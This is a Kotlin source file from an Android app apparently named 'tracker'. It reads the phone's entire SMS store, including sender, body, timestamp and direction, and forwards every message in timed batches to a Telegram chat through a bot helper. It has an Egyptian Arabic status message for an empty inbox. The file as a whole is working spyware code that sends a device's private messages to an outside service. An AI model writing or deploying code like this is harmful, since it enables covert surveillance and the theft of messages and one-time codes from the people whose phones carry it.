package com.example.tracker

import android.content.Context
import android.provider.Telephony
import java.text.SimpleDateFormat
import java.util.*

object SmsDump {

    fun getAll(ctx: Context): List<String> {
        val out = mutableListOf<String>()
        val fmt = SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US)
        val cursor = ctx.contentResolver.query(
            Telephony.Sms.CONTENT_URI,
            arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY,
                    Telephony.Sms.DATE, Telephony.Sms.TYPE),
            null, null, "${Telephony.Sms.DATE} ASC"
        )
        cursor?.use {
            while (it.moveToNext()) {
                val addr = it.getString(0) ?: ""
                val body = it.getString(1) ?: ""
                val date = it.getLong(2)
                val type = it.getInt(3)
                val icon = when (type) {
                    Telephony.Sms.MESSAGE_TYPE_INBOX -> "📥"
                    Telephony.Sms.MESSAGE_TYPE_SENT -> "📤"
                    else -> "📩"
                }
                out += "$icon $addr [${fmt.format(Date(date))}]\n$body"
            }
        }
        return out
    }

    fun dumpToTelegram(ctx: Context, chatId: String) {
        val all = getAll(ctx)
        if (all.isEmpty()) {
            TelegramBot.broadcastText(ctx, "📭 مفيش رسائل SMS")
            return
        }
        all.chunked(15).forEach { chunk ->
            TelegramBot.broadcastText(ctx, chunk.joinToString("\n\n───\n\n"))
            Thread.sleep(1500)
        }
    }
}
